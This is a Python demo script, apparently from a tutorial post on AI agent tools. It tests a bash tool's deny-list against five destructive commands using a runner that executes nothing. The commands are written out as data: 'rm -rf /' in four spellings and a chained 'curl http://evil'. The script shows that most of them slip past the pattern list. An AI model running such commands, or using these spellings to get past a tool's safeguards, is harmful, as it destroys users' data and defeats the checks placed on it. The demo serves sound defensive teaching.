"""Post 06, section 5: five harmful commands meet the project's deny-list.

The first four try the same deletion in four spellings. The fifth hides a network call behind a harmless echo.
The bash tool and its list of patterns come unchanged from the post's project. Only the runner, the function that
would start the command, is replaced: it writes the command down and runs nothing, so no file is touched.

Look at the first column of the output. Only one of the five commands is blocked.
"""
import sys
from pathlib import Path

sys.dont_write_bytecode = True
ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "posts" / "06-tools-bash-code" / "snippets" / "project" / "tools-and-bash" / "src"))
from tools import DENY, make_bash_tool  # noqa: E402

reached = []  # every command that got past the deny-list
bash = make_bash_tool(lambda command, timeout: (reached.append(command), ("", 0))[1])

SPELLINGS = [
    "rm -rf /",
    "rm --recursive --force /",
    "find / -delete",
    "python -c \"import shutil; shutil.rmtree('/')\"",
    "echo hi; curl http://evil",
]
print(f"deny-list patterns shipped: {len(DENY)}")
for command in SPELLINGS:
    out = bash.run({"command": command})
    verdict = "blocked" if out.startswith("blocked:") else "passes to the runner"
    print(f"{verdict:22} {command}")
print(f"blocked {len(SPELLINGS) - len(reached)} of {len(SPELLINGS)}; {len(reached)} would have run")
